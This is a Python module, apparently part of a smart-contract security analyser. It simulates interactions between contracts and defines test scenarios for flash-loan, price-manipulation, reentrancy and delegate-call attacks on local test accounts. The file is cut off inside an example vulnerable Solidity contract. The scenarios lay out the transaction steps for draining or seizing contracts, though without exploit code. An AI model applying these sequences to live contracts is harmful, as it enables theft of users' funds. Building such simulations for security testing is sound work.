# \!/usr/bin/env python3
"""
Web3 多合约交互场景模拟

提供复杂交易场景的建模和模拟能力，支持多合约交互、复杂攻击向量测试和安全分析。

作者: Claude
日期: 2025-05-08
"""

import asyncio
import json
import logging
import os
import time
import uuid
from collections.abc import Callable
from datetime import datetime
from enum import Enum, auto
from typing import Any, Dict, List, Optional, Set, Tuple, Union


# 配置日志
logger = logging.getLogger(__name__)

# 导入模块
from ..models import (
    AnalysisResult,
    CodeLocation,
    ContractModel,
    FindingConfidence,
    FindingSeverity,
    SecurityFinding,
)
from .transaction_simulator import TransactionScenario, TransactionSimulator


class Account:
    """账户模型，用于跟踪地址、余额和交易历史"""

    def __init__(
        self,
        address: str,
        initial_balance: int = 0,
        is_contract: bool = False,
        name: Optional[str] = None,
    ):
        """
        初始化账户

        Args:
            address: 账户地址
            initial_balance: 初始余额（单位：wei）
            is_contract: 是否为合约账户
            name: 账户名称（可选）
        """
        self.address = address
        self.balance = initial_balance
        self.is_contract = is_contract
        self.name = name or f"Account_{address[-6:]}"
        self.transaction_history = []
        self.storage = {}  # 合约存储
        self.created_at = datetime.now()

    def update_balance(self, new_balance: int) -> None:
        """
        更新账户余额

        Args:
            new_balance: 新余额
        """
        old_balance = self.balance
        self.balance = new_balance

        # 记录余额变化
        if new_balance != old_balance:
            self.transaction_history.append(
                {
                    "type": "balance_change",
                    "old_balance": old_balance,
                    "new_balance": new_balance,
                    "timestamp": datetime.now().isoformat(),
                }
            )

    def record_transaction(self, tx_data: Dict[str, Any]) -> None:
        """
        记录交易

        Args:
            tx_data: 交易数据
        """
        tx_record = tx_data.copy()
        tx_record["timestamp"] = datetime.now().isoformat()
        self.transaction_history.append(tx_record)

    def to_dict(self) -> Dict[str, Any]:
        """转换为字典"""
        return {
            "address": self.address,
            "name": self.name,
            "balance": self.balance,
            "is_contract": self.is_contract,
            "transaction_count": len(self.transaction_history),
            "created_at": self.created_at.isoformat(),
        }


class ContractMapping:
    """合约映射类，跟踪合约之间的关系"""

    def __init__(self) -> None:
        """初始化合约映射"""
        self.contracts = {}  # 地址到合约模型的映射
        self.accounts = {}  # 地址到账户的映射
        self.relationships = {}  # 合约间关系
        self.deployment_sequence = []  # 部署顺序

    def add_contract(self, address: str, contract_model: ContractModel) -> None:
        """
        添加合约

        Args:
            address: 合约地址
            contract_model: 合约模型
        """
        self.contracts[address] = contract_model

        # 创建合约账户
        if address not in self.accounts:
            account = Account(address, is_contract=True, name=contract_model.name)
            self.accounts[address] = account
        else:
            self.accounts[address].is_contract = True
            self.accounts[address].name = contract_model.name

        # 记录部署顺序
        self.deployment_sequence.append(address)

    def add_account(
        self, address: str, initial_balance: int = 0, name: Optional[str] = None
    ) -> None:
        """
        添加账户

        Args:
            address: 账户地址
            initial_balance: 初始余额
            name: 账户名称
        """
        if address not in self.accounts:
            account = Account(address, initial_balance, name=name)
            self.accounts[address] = account
        else:
            account = self.accounts[address]
            account.balance = initial_balance
            if name:
                account.name = name

    def add_relationship(
        self,
        from_address: str,
        to_address: str,
        relationship_type: str,
        metadata: Dict[str, Any] = None,
    ) -> None:
        """
        添加合约间关系

        Args:
            from_address: 源合约地址
            to_address: 目标合约地址
            relationship_type: 关系类型
            metadata: 关系元数据
        """
        if from_address not in self.relationships:
            self.relationships[from_address] = {}

        self.relationships[from_address][to_address] = {
            "type": relationship_type,
            "metadata": metadata or {},
        }

    def get_contract(self, address: str) -> Optional[ContractModel]:
        """
        获取合约

        Args:
            address: 合约地址

        Returns:
            合约模型或None
        """
        return self.contracts.get(address)

    def get_account(self, address: str) -> Optional[Account]:
        """
        获取账户

        Args:
            address: 账户地址

        Returns:
            账户或None
        """
        return self.accounts.get(address)

    def get_relationships(self, address: str) -> Dict[str, Dict[str, Any]]:
        """
        获取合约关系

        Args:
            address: 合约地址

        Returns:
            关系字典
        """
        return self.relationships.get(address, {})

    def get_dependent_contracts(self, address: str) -> List[str]:
        """
        获取依赖该合约的合约列表

        Args:
            address: 合约地址

        Returns:
            依赖合约地址列表
        """
        dependents = []
        for from_addr, relations in self.relationships.items():
            for to_addr, relation in relations.items():
                if to_addr == address:
                    dependents.append(from_addr)

        return dependents

    def to_dict(self) -> Dict[str, Any]:
        """转换为字典"""
        return {
            "contracts": {addr: model.id for addr, model in self.contracts.items()},
            "accounts": {addr: account.to_dict() for addr, account in self.accounts.items()},
            "relationships": self.relationships,
            "deployment_sequence": self.deployment_sequence,
        }


class MultiContractScenario(TransactionScenario):
    """多合约交互场景模型"""

    def __init__(
        self,
        name: str,
        description: str,
        contract_mapping: ContractMapping,
        transactions: List[Dict[str, Any]],
        expected_results: Optional[Dict[str, Any]] = None,
        environment: Optional[Dict[str, Any]] = None,
    ):
        """
        初始化多合约交互场景

        Args:
            name: 场景名称
            description: 场景描述
            contract_mapping: 合约映射
            transactions: 交易列表
            expected_results: 期望结果
            environment: 环境配置
        """
        super().__init__(
            name=name,
            description=description,
            transactions=transactions,
            expected_results=expected_results,
            environment=environment,
        )
        self.contract_mapping = contract_mapping
        self.contract_addresses = {}  # 合约名称到地址的映射

    def to_dict(self) -> Dict[str, Any]:
        """转换为字典"""
        data = super().to_dict()
        data["contract_mapping"] = self.contract_mapping.to_dict()
        data["contract_addresses"] = self.contract_addresses
        return data

    @classmethod
    def from_dict(cls, data: Dict[str, Any]) -> "MultiContractScenario":
        """
        从字典创建

        Args:
            data: 字典数据

        Returns:
            多合约交互场景实例
        """
        # 创建基础场景
        base_scenario = TransactionScenario.from_dict(data)

        # 创建合约映射
        mapping_data = data.get("contract_mapping", {})
        contract_mapping = ContractMapping()

        # 填充合约映射
        for address, contract_id in mapping_data.get("contracts", {}).items():
            # 注意：这里需要合约模型实例，但字典中只有ID
            # 实际使用时需要从外部获取合约模型
            contract_model = ContractModel(id=contract_id, name=contract_id)
            contract_mapping.add_contract(address, contract_model)

        # 填充账户
        for address, account_data in mapping_data.get("accounts", {}).items():
            contract_mapping.add_account(
                address, account_data.get("balance", 0), account_data.get("name")
            )

        # 填充关系
        for from_addr, relations in mapping_data.get("relationships", {}).items():
            for to_addr, relation in relations.items():
                contract_mapping.add_relationship(
                    from_addr, to_addr, relation.get("type", "unknown"), relation.get("metadata")
                )

        # 创建多合约场景
        scenario = cls(
            name=base_scenario.name,
            description=base_scenario.description,
            contract_mapping=contract_mapping,
            transactions=base_scenario.transactions,
            expected_results=base_scenario.expected_results,
            environment=base_scenario.environment,
        )

        # 复制其他属性
        scenario.results = base_scenario.results
        scenario.success = base_scenario.success
        scenario.error = base_scenario.error
        scenario.contract_addresses = data.get("contract_addresses", {})

        return scenario

    def update_contract_address(self, contract_name: str, address: str) -> None:
        """
        更新合约地址映射

        Args:
            contract_name: 合约名称
            address: 合约地址
        """
        self.contract_addresses[contract_name] = address


class MultiContractSimulator:
    """多合约交互模拟器"""

    def __init__(self, config: Optional[Dict[str, Any]] = None) -> None:
        """
        初始化模拟器

        Args:
            config: 配置字典
        """
        self.config = config or {}
        self.simulator = TransactionSimulator(self.config)
        self.deployed_contracts = {}  # 合约名称到地址的映射
        self.accounts = {}  # 地址到余额的映射

    async def initialize(self) -> bool:
        """
        初始化模拟器

        Returns:
            初始化是否成功
        """
        return await self.simulator.initialize()

    async def start_environment(self) -> Tuple[bool, Optional[str]]:
        """
        启动模拟环境

        Returns:
            (成功标志, 错误消息)
        """
        return await self.simulator.start_environment()

    async def stop_environment(self) -> None:
        """停止模拟环境"""
        await self.simulator.stop_environment()

    async def deploy_contracts(
        self, scenario: MultiContractScenario, options: Optional[Dict[str, Any]] = None
    ) -> Tuple[bool, Optional[str]]:
        """
        部署多个合约

        Args:
            scenario: 多合约交互场景
            options: 部署选项

        Returns:
            (成功标志, 错误消息)
        """
        options = options or {}
        deployment_sequence = scenario.contract_mapping.deployment_sequence

        # 如果没有指定部署顺序，使用合约映射中的所有合约
        if not deployment_sequence:
            deployment_sequence = list(scenario.contract_mapping.contracts.keys())

        try:
            # 按顺序部署合约
            for address in deployment_sequence:
                contract_model = scenario.contract_mapping.get_contract(address)
                if not contract_model:
                    logger.warning(f"未找到地址 {address} 的合约模型，跳过部署")
                    continue

                logger.info(f"部署合约: {contract_model.name}")
                success, contract_address, error = await self.simulator.deploy_contract(
                    contract_model, options
                )

                if not success:
                    return False, f"部署合约 {contract_model.name} 失败: {error}"

                # 更新合约地址映射
                self.deployed_contracts[contract_model.name] = contract_address
                scenario.update_contract_address(contract_model.name, contract_address)

                logger.info(f"合约 {contract_model.name} 部署成功: {contract_address}")

            return True, None

        except Exception as e:
            logger.error(f"部署合约时出错: {e}")
            return False, f"部署合约时出错: {e}"

    async def set_up_accounts(
        self, scenario: MultiContractScenario, options: Optional[Dict[str, Any]] = None
    ) -> Tuple[bool, Optional[str]]:
        """
        设置账户

        Args:
            scenario: 多合约交互场景
            options: 设置选项

        Returns:
            (成功标志, 错误消息)
        """
        options = options or {}
        try:
            # 设置每个账户的余额
            for address, account in scenario.contract_mapping.accounts.items():
                if account.is_contract:
                    continue  # 跳过合约账户

                if account.balance > 0:
                    # 设置账户余额
                    # 注意：在真实环境中，这需要通过发送交易来实现
                    # 这里假设模拟环境允许直接设置余额
                    logger.info(f"设置账户 {account.name} ({address}) 余额: {account.balance}")

                    # 记录账户余额
                    self.accounts[address] = account.balance

            return True, None

        except Exception as e:
            logger.error(f"设置账户时出错: {e}")
            return False, f"设置账户时出错: {e}"

    async def prepare_transactions(self, scenario: MultiContractScenario) -> List[Dict[str, Any]]:
        """
        准备交易列表

        Args:
            scenario: 多合约交互场景

        Returns:
            准备好的交易列表
        """
        prepared_txs = []

        # 替换交易中的合约名称为实际部署的地址
        for tx in scenario.transactions:
            prepared_tx = tx.copy()

            # 如果to字段是合约名称，替换为实际地址
            if "to" in prepared_tx and prepared_tx["to"] in self.deployed_contracts:
                prepared_tx["to"] = self.deployed_contracts[prepared_tx["to"]]

            # 如果function字段包含合约名称，替换为实际地址
            if "function" in prepared_tx:
                func = prepared_tx["function"]
                for contract_name, address in self.deployed_contracts.items():
                    # 替换形如 ContractName.method(args) 的模式
                    if f"{contract_name}." in func:
                        func = func.replace(f"{contract_name}.", f"{address}.")
                prepared_tx["function"] = func

            prepared_txs.append(prepared_tx)

        return prepared_txs

    async def run_scenario(
        self, scenario: MultiContractScenario, options: Optional[Dict[str, Any]] = None
    ) -> MultiContractScenario:
        """
        运行多合约交互场景

        Args:
            scenario: 多合约交互场景
            options: 运行选项

        Returns:
            更新后的场景
        """
        options = options or {}
        logger.info(f"开始运行多合约交互场景: {scenario.name}")

        try:
            # 部署合约
            deploy_success, deploy_error = await self.deploy_contracts(scenario, options)
            if not deploy_success:
                scenario.success = False
                scenario.error = deploy_error
                logger.error(f"场景 {scenario.name} 失败: {deploy_error}")
                return scenario

            # 设置账户
            setup_success, setup_error = await self.set_up_accounts(scenario, options)
            if not setup_success:
                scenario.success = False
                scenario.error = setup_error
                logger.error(f"场景 {scenario.name} 失败: {setup_error}")
                return scenario

            # 准备交易
            prepared_txs = await self.prepare_transactions(scenario)

            # 创建一个基本的交易场景
            tx_scenario = TransactionScenario(
                name=scenario.name,
                description=scenario.description,
                transactions=prepared_txs,
                expected_results=scenario.expected_results,
                environment=scenario.environment,
            )

            # 使用第一个合约地址作为主合约地址
            main_contract_address = next(iter(self.deployed_contracts.values()), None)
            if not main_contract_address:
                scenario.success = False
                scenario.error = "未找到已部署的合约"
                logger.error(f"场景 {scenario.name} 失败: 未找到已部署的合约")
                return scenario

            # 运行交易场景
            result = await self.simulator.run_scenario(main_contract_address, tx_scenario)

            # 更新多合约场景
            scenario.results = result.results
            scenario.success = result.success
            scenario.error = result.error

            if result.success:
                logger.info(f"场景 {scenario.name} 成功")
            else:
                logger.warning(f"场景 {scenario.name} 失败: {result.error}")

            return scenario

        except Exception as e:
            logger.error(f"运行场景失败: {e}")
            scenario.success = False
            scenario.error = f"运行场景出错: {e}"
            return scenario

    async def run_multiple_scenarios(
        self, scenarios: List[MultiContractScenario], options: Optional[Dict[str, Any]] = None
    ) -> List[MultiContractScenario]:
        """
        运行多个场景

        Args:
            scenarios: 场景列表
            options: 运行选项

        Returns:
            更新后的场景列表
        """
        results = []

        # 启动环境
        success, error = await self.start_environment()
        if not success:
            logger.error(f"启动环境失败: {error}")
            # 将所有场景标记为失败
            for scenario in scenarios:
                scenario.success = False
                scenario.error = f"启动环境失败: {error}"
                results.append(scenario)
            return results

        try:
            # 运行每个场景
            for scenario in scenarios:
                # 为每个场景重置状态
                self.deployed_contracts = {}
                self.accounts = {}

                # 运行场景
                result = await self.run_scenario(scenario, options)
                results.append(result)

        finally:
            # 停止环境
            await self.stop_environment()

        return results

    async def analyze_scenario(
        self,
        scenario: MultiContractScenario,
        analysis_type: str = "security",
        options: Optional[Dict[str, Any]] = None,
    ) -> List[SecurityFinding]:
        """
        分析场景

        Args:
            scenario: 多合约交互场景
            analysis_type: 分析类型
            options: 分析选项

        Returns:
            安全发现列表
        """
        options = options or {}
        findings = []

        # 检查是否运行成功
        if not scenario.success:
            finding = SecurityFinding(
                id=f"SCENARIO_EXECUTION_FAILED_{uuid.uuid4().hex[:8]}",
                title="场景执行失败",
                description=f"多合约交互场景 '{scenario.name}' 执行失败: {scenario.error}",
                severity=FindingSeverity.MEDIUM,
                confidence=FindingConfidence.HIGH,
                category="SCENARIO_EXECUTION",
                detector="MultiContractSimulator",
            )
            findings.append(finding)
            return findings

        # 根据分析类型进行不同的分析
        if analysis_type == "security":
            # 安全分析
            await self._analyze_security(scenario, findings, options)

        elif analysis_type == "performance":
            # 性能分析
            await self._analyze_performance(scenario, findings, options)

        elif analysis_type == "gas":
            # Gas分析
            await self._analyze_gas(scenario, findings, options)

        else:
            logger.warning(f"未知的分析类型: {analysis_type}")

        return findings

    async def _analyze_security(
        self,
        scenario: MultiContractScenario,
        findings: List[SecurityFinding],
        options: Dict[str, Any],
    ) -> None:
        """
        安全分析

        Args:
            scenario: 多合约交互场景
            findings: 安全发现列表（将添加到此列表）
            options: 分析选项
        """
        # 检查结果中的状态变化
        for tx_id, tx_result in scenario.results.items():
            if not isinstance(tx_result, dict):
                continue

            # 检查交易是否失败但被标记为必须成功
            if not tx_result.get("success", True) and tx_id.startswith("tx_"):
                tx_index = int(tx_id.split("_")[1])
                if tx_index < len(scenario.transactions) and scenario.transactions[tx_index].get(
                    "must_succeed", True
                ):
                    finding = SecurityFinding(
                        id=f"TRANSACTION_FAILED_{uuid.uuid4().hex[:8]}",
                        title="必要交易失败",
                        description=(
                            f"在多合约交互场景 '{scenario.name}' 中，"
                            f"交易 {tx_index} 被标记为必须成功，但执行失败: "
                            f"{tx_result.get('error', '未知错误')}"
                        ),
                        severity=FindingSeverity.MEDIUM,
                        confidence=FindingConfidence.HIGH,
                        category="TRANSACTION_EXECUTION",
                        detector="MultiContractSimulator",
                    )
                    findings.append(finding)

        # 检查验证结果
        validation_result = scenario.results.get("validation", {})
        if not validation_result.get("success", True):
            # 收集失败的检查
            failed_checks = []
            for check_name, check_result in validation_result.get("checks", {}).items():
                if not check_result.get("success", True):
                    failed_checks.append(
                        {
                            "name": check_name,
                            "expected": check_result.get("expected"),
                            "actual": check_result.get("actual"),
                            "function": check_result.get("function", ""),
                        }
                    )

            if failed_checks:
                # 创建验证失败的发现
                finding = SecurityFinding(
                    id=f"VALIDATION_FAILED_{uuid.uuid4().hex[:8]}",
                    title="场景验证失败",
                    description=(
                        f"多合约交互场景 '{scenario.name}' 的验证失败。"
                        f"以下检查未通过:\n\n"
                        + "\n".join(
                            [
                                f"- {check['name']}: 期望 {check['expected']}，"
                                f"实际 {check['actual']}"
                                + (f" (函数: {check['function']})" if check["function"] else "")
                                for check in failed_checks
                            ]
                        )
                    ),
                    severity=FindingSeverity.HIGH,
                    confidence=FindingConfidence.HIGH,
                    category="SCENARIO_VALIDATION",
                    detector="MultiContractSimulator",
                )
                findings.append(finding)

    async def _analyze_performance(
        self,
        scenario: MultiContractScenario,
        findings: List[SecurityFinding],
        options: Dict[str, Any],
    ) -> None:
        """
        性能分析

        Args:
            scenario: 多合约交互场景
            findings: 安全发现列表（将添加到此列表）
            options: 分析选项
        """
        # 性能分析逻辑
        # 目前为简单实现，可以根据需要扩展
        pass

    async def _analyze_gas(
        self,
        scenario: MultiContractScenario,
        findings: List[SecurityFinding],
        options: Dict[str, Any],
    ) -> None:
        """
        Gas分析

        Args:
            scenario: 多合约交互场景
            findings: 安全发现列表（将添加到此列表）
            options: 分析选项
        """
        # Gas分析逻辑
        # 目前为简单实现，可以根据需要扩展
        pass


class ScenarioFactory:
    """场景工厂类"""

    @staticmethod
    def create_flash_loan_attack_scenario(
        vulnerable_contract: ContractModel,
        attacker_contract: ContractModel,
        flash_loan_provider: ContractModel,
        initial_funds: int = 1000000000000000000,  # 1 ETH
        loan_amount: int = 100000000000000000000,  # 100 ETH
    ) -> MultiContractScenario:
        """
        创建闪电贷攻击场景

        Args:
            vulnerable_contract: 易受攻击的合约
            attacker_contract: 攻击者合约
            flash_loan_provider: 闪电贷提供者合约
            initial_funds: 初始资金
            loan_amount: 贷款金额

        Returns:
            多合约交互场景
        """
        # 创建合约映射
        contract_mapping = ContractMapping()

        # 添加合约
        attacker_address = "0x70997970C51812dc3A010C7d01b50e0d17dc79C8"
        vuln_address = "0x90F79bf6EB2c4f870365E785982E1f101E93b906"
        provider_address = "0x3C44CdDdB6a900fa2b585dd299e03d12FA4293BC"

        contract_mapping.add_contract(vuln_address, vulnerable_contract)
        contract_mapping.add_contract(attacker_address, attacker_contract)
        contract_mapping.add_contract(provider_address, flash_loan_provider)

        # 添加账户
        owner_address = "0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266"
        user_address = "0x15d34AAf54267DB7D7c367839AAf71A00a2C6A65"

        contract_mapping.add_account(owner_address, initial_funds, "Owner")
        contract_mapping.add_account(user_address, initial_funds, "User")

        # 添加关系
        contract_mapping.add_relationship(
            attacker_address, vuln_address, "attack_target", {"attack_type": "flash_loan"}
        )

        contract_mapping.add_relationship(
            attacker_address, provider_address, "borrows_from", {"loan_amount": loan_amount}
        )

        # 创建交易序列
        transactions = [
            # 部署合约交易已由模拟器处理
            # 所有者设置易受攻击合约的初始状态
            {
                "from": owner_address,
                "to": vuln_address,
                "function": "initialize()",
                "value": "0",
                "description": "初始化易受攻击的合约",
            },
            # 用户与易受攻击合约交互
            {
                "from": user_address,
                "to": vuln_address,
                "function": "deposit()",
                "value": str(initial_funds // 2),
                "description": "用户存入资金",
            },
            # 攻击者执行闪电贷攻击
            {
                "from": attacker_address,
                "to": provider_address,
                "function": f"flashLoan({attacker_address}, {loan_amount})",
                "value": "0",
                "description": "攻击者发起闪电贷",
            },
            # 检查攻击结果
            {
                "from": attacker_address,
                "to": attacker_address,
                "function": "getProfit()",
                "value": "0",
                "description": "检查攻击者获得的利润",
            },
        ]

        # 创建场景
        scenario = MultiContractScenario(
            name="闪电贷攻击场景",
            description="模拟闪电贷攻击，从贷款提供者借款，利用目标合约漏洞，然后返还贷款",
            contract_mapping=contract_mapping,
            transactions=transactions,
            expected_results={
                "attacker_profit": {
                    "type": "state",
                    "function": f"{attacker_address}.getProfit()",
                    "expected": "0",
                    "operator": ">",
                },
                "user_balance": {
                    "type": "balance",
                    "account": user_address,
                    "expected": str(initial_funds // 2),
                    "operator": "<",
                },
            },
        )

        return scenario

    @staticmethod
    def create_price_manipulation_scenario(
        dex_contract: ContractModel,
        token_contract: ContractModel,
        lp_contract: Optional[ContractModel] = None,
        attacker_initial_funds: int = 100000000000000000000,  # 100 ETH
    ) -> MultiContractScenario:
        """
        创建价格操纵攻击场景

        Args:
            dex_contract: DEX合约
            token_contract: 代币合约
            lp_contract: 流动性提供者合约（可选）
            attacker_initial_funds: 攻击者初始资金

        Returns:
            多合约交互场景
        """
        # 创建合约映射
        contract_mapping = ContractMapping()

        # 添加合约
        dex_address = "0x3C44CdDdB6a900fa2b585dd299e03d12FA4293BC"
        token_address = "0x90F79bf6EB2c4f870365E785982E1f101E93b906"

        contract_mapping.add_contract(dex_address, dex_contract)
        contract_mapping.add_contract(token_address, token_contract)

        # 添加LP合约（如果提供）
        lp_address = None
        if lp_contract:
            lp_address = "0x70997970C51812dc3A010C7d01b50e0d17dc79C8"
            contract_mapping.add_contract(lp_address, lp_contract)

        # 添加账户
        owner_address = "0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266"
        attacker_address = "0x15d34AAf54267DB7D7c367839AAf71A00a2C6A65"
        user_address = "0x9965507D1a55bcC2695C58ba16FB37d819B0A4dc"

        contract_mapping.add_account(owner_address, 10000000000000000000, "Owner")  # 10 ETH
        contract_mapping.add_account(attacker_address, attacker_initial_funds, "Attacker")
        contract_mapping.add_account(user_address, 5000000000000000000, "User")  # 5 ETH

        # 添加关系
        contract_mapping.add_relationship(
            dex_address, token_address, "trades", {"token_type": "ERC20"}
        )

        if lp_address:
            contract_mapping.add_relationship(lp_address, dex_address, "provides_liquidity", {})

            contract_mapping.add_relationship(lp_address, token_address, "uses_token", {})

        # 创建交易序列
        transactions = [
            # 部署合约交易已由模拟器处理
            # 初始化DEX
            {
                "from": owner_address,
                "to": dex_address,
                "function": "initialize()",
                "value": "1000000000000000000",  # 1 ETH
                "description": "初始化DEX",
            },
            # 为DEX添加代币
            {
                "from": owner_address,
                "to": dex_address,
                "function": f"addToken({token_address})",
                "value": "0",
                "description": "将代币添加到DEX",
            },
            # 记录初始价格
            {
                "from": user_address,
                "to": dex_address,
                "function": f"getPrice({token_address})",
                "value": "0",
                "description": "获取初始价格",
            },
            # 攻击者大量买入代币
            {
                "from": attacker_address,
                "to": dex_address,
                "function": f"buy({token_address}, 1000000000000000000)",
                "value": "50000000000000000000",  # 50 ETH
                "description": "攻击者大量买入代币",
            },
            # 记录价格变化
            {
                "from": attacker_address,
                "to": dex_address,
                "function": f"getPrice({token_address})",
                "value": "0",
                "description": "获取价格（上涨后）",
            },
            # 用户以高价买入
            {
                "from": user_address,
                "to": dex_address,
                "function": f"buy({token_address}, 100000000000000000)",
                "value": "5000000000000000000",  # 5 ETH
                "description": "用户以高价买入",
            },
            # 攻击者抛售代币
            {
                "from": attacker_address,
                "to": dex_address,
                "function": f"sell({token_address}, 1000000000000000000)",
                "value": "0",
                "description": "攻击者抛售代币",
            },
            # 记录最终价格
            {
                "from": user_address,
                "to": dex_address,
                "function": f"getPrice({token_address})",
                "value": "0",
                "description": "获取最终价格（下跌后）",
            },
        ]

        # 创建场景
        scenario = MultiContractScenario(
            name="价格操纵攻击场景",
            description="模拟价格操纵攻击，通过大量交易人为抬高代币价格，诱使其他用户高价买入，然后抛售获利",
            contract_mapping=contract_mapping,
            transactions=transactions,
            expected_results={
                "attacker_profit": {
                    "type": "balance",
                    "account": attacker_address,
                    "expected": str(attacker_initial_funds),
                    "operator": ">",
                },
                "user_loss": {
                    "type": "balance",
                    "account": user_address,
                    "expected": "5000000000000000000",  # 5 ETH
                    "operator": "<",
                },
            },
        )

        return scenario

    @staticmethod
    def create_reentrancy_attack_scenario(
        vulnerable_contract: ContractModel,
        attacker_contract: ContractModel,
        initial_funds: int = 10000000000000000000,  # 10 ETH
    ) -> MultiContractScenario:
        """
        创建重入攻击场景

        Args:
            vulnerable_contract: 易受攻击的合约
            attacker_contract: 攻击者合约
            initial_funds: 初始资金

        Returns:
            多合约交互场景
        """
        # 创建合约映射
        contract_mapping = ContractMapping()

        # 添加合约
        vuln_address = "0x3C44CdDdB6a900fa2b585dd299e03d12FA4293BC"
        attacker_address = "0x90F79bf6EB2c4f870365E785982E1f101E93b906"

        contract_mapping.add_contract(vuln_address, vulnerable_contract)
        contract_mapping.add_contract(attacker_address, attacker_contract)

        # 添加账户
        owner_address = "0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266"
        user1_address = "0x15d34AAf54267DB7D7c367839AAf71A00a2C6A65"
        user2_address = "0x9965507D1a55bcC2695C58ba16FB37d819B0A4dc"

        contract_mapping.add_account(owner_address, initial_funds, "Owner")
        contract_mapping.add_account(user1_address, initial_funds, "User1")
        contract_mapping.add_account(user2_address, initial_funds, "User2")
        contract_mapping.add_account(attacker_address, 1000000000000000000, "Attacker")  # 1 ETH

        # 添加关系
        contract_mapping.add_relationship(
            attacker_address, vuln_address, "attacks", {"attack_type": "reentrancy"}
        )

        # 创建交易序列
        transactions = [
            # 部署合约交易已由模拟器处理
            # 向易受攻击合约添加资金
            {
                "from": owner_address,
                "to": vuln_address,
                "function": "deposit()",
                "value": "5000000000000000000",  # 5 ETH
                "description": "所有者存入资金",
            },
            # 用户也存入资金
            {
                "from": user1_address,
                "to": vuln_address,
                "function": "deposit()",
                "value": "3000000000000000000",  # 3 ETH
                "description": "用户1存入资金",
            },
            {
                "from": user2_address,
                "to": vuln_address,
                "function": "deposit()",
                "value": "2000000000000000000",  # 2 ETH
                "description": "用户2存入资金",
            },
            # 攻击者启动重入攻击
            {
                "from": attacker_address,
                "to": attacker_address,
                "function": f"attack({vuln_address})",
                "value": "1000000000000000000",  # 1 ETH
                "description": "攻击者启动重入攻击",
            },
            # 检查攻击后的合约余额
            {
                "from": owner_address,
                "to": vuln_address,
                "function": "getBalance()",
                "value": "0",
                "description": "检查合约剩余余额",
            },
            # 检查攻击者余额
            {
                "from": attacker_address,
                "to": attacker_address,
                "function": "getBalance()",
                "value": "0",
                "description": "检查攻击者余额",
            },
            # 用户尝试取款
            {
                "from": user1_address,
                "to": vuln_address,
                "function": "withdraw(1000000000000000000)",  # 1 ETH
                "value": "0",
                "description": "用户1尝试取款",
                "expected_to_fail": True,
            },
        ]

        # 创建场景
        scenario = MultiContractScenario(
            name="重入攻击场景",
            description="模拟重入攻击，攻击者合约在接收到资金时再次调用易受攻击合约的提款函数",
            contract_mapping=contract_mapping,
            transactions=transactions,
            expected_results={
                "attacker_profit": {
                    "type": "balance",
                    "account": attacker_address,
                    "expected": "1000000000000000000",  # 1 ETH
                    "operator": ">",
                },
                "contract_drained": {
                    "type": "balance",
                    "account": vuln_address,
                    "expected": "10000000000000000000",  # 10 ETH
                    "operator": "<",
                },
            },
        )

        return scenario

    @staticmethod
    def create_delegate_call_attack_scenario(
        proxy_contract: ContractModel,
        logic_contract: ContractModel,
        attacker_contract: ContractModel,
        initial_funds: int = 5000000000000000000,  # 5 ETH
    ) -> MultiContractScenario:
        """
        创建委托调用攻击场景

        Args:
            proxy_contract: 代理合约
            logic_contract: 逻辑合约
            attacker_contract: 攻击者合约
            initial_funds: 初始资金

        Returns:
            多合约交互场景
        """
        # 创建合约映射
        contract_mapping = ContractMapping()

        # 添加合约
        proxy_address = "0x3C44CdDdB6a900fa2b585dd299e03d12FA4293BC"
        logic_address = "0x90F79bf6EB2c4f870365E785982E1f101E93b906"
        attacker_address = "0x70997970C51812dc3A010C7d01b50e0d17dc79C8"

        contract_mapping.add_contract(proxy_address, proxy_contract)
        contract_mapping.add_contract(logic_address, logic_contract)
        contract_mapping.add_contract(attacker_address, attacker_contract)

        # 添加账户
        owner_address = "0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266"
        user_address = "0x15d34AAf54267DB7D7c367839AAf71A00a2C6A65"

        contract_mapping.add_account(owner_address, initial_funds, "Owner")
        contract_mapping.add_account(user_address, initial_funds, "User")
        contract_mapping.add_account(attacker_address, 1000000000000000000, "Attacker")  # 1 ETH

        # 添加关系
        contract_mapping.add_relationship(
            proxy_address,
            logic_address,
            "delegates_to",
            {"relationship": "proxy_to_implementation"},
        )

        contract_mapping.add_relationship(
            attacker_address, proxy_address, "attacks", {"attack_type": "delegate_call"}
        )

        # 创建交易序列
        transactions = [
            # 部署合约交易已由模拟器处理
            # 初始化代理合约
            {
                "from": owner_address,
                "to": proxy_address,
                "function": f"setImplementation({logic_address})",
                "value": "0",
                "description": "设置代理合约的实现",
            },
            # 向代理合约添加资金
            {
                "from": owner_address,
                "to": proxy_address,
                "function": "deposit()",
                "value": "3000000000000000000",  # 3 ETH
                "description": "所有者向代理合约存入资金",
            },
            # 用户也存入资金
            {
                "from": user_address,
                "to": proxy_address,
                "function": "deposit()",
                "value": "2000000000000000000",  # 2 ETH
                "description": "用户向代理合约存入资金",
            },
            # 攻击者攻击代理合约
            {
                "from": attacker_address,
                "to": attacker_address,
                "function": f"attack({proxy_address})",
                "value": "0",
                "description": "攻击者启动委托调用攻击",
            },
            # 检查代理合约的所有者
            {
                "from": owner_address,
                "to": proxy_address,
                "function": "owner()",
                "value": "0",
                "description": "检查代理合约的所有者",
            },
            # 尝试提取资金
            {
                "from": attacker_address,
                "to": proxy_address,
                "function": "withdrawAll()",
                "value": "0",
                "description": "攻击者尝试提取所有资金",
            },
        ]

        # 创建场景
        scenario = MultiContractScenario(
            name="委托调用攻击场景",
            description="模拟委托调用攻击，攻击者利用代理合约的漏洞获取合约控制权并取走资金",
            contract_mapping=contract_mapping,
            transactions=transactions,
            expected_results={
                "owner_change": {
                    "type": "state",
                    "function": "owner()",
                    "expected": attacker_address,
                    "operator": "==",
                },
                "funds_drained": {
                    "type": "balance",
                    "account": proxy_address,
                    "expected": "5000000000000000000",  # 5 ETH
                    "operator": "<",
                },
                "attacker_profit": {
                    "type": "balance",
                    "account": attacker_address,
                    "expected": "1000000000000000000",  # 1 ETH
                    "operator": ">",
                },
            },
        )

        return scenario


# 示例用法
if __name__ == "__main__":
    import asyncio

    async def main() -> None:
        # 创建合约模型
        from ..models import ContractLanguage, ContractModel

        vuln_contract = ContractModel(
            id="vuln_contract",
            name="VulnerableBank",
            language=ContractLanguage.SOLIDITY,
            source_code={
                "VulnerableBank.sol": """
                // SPDX-License-Identifier: MIT
                pragma solidity ^0.8.0;

                contract VulnerableBank {
                    mapping(address => uint256) public balances;

                    function deposit() public payable {
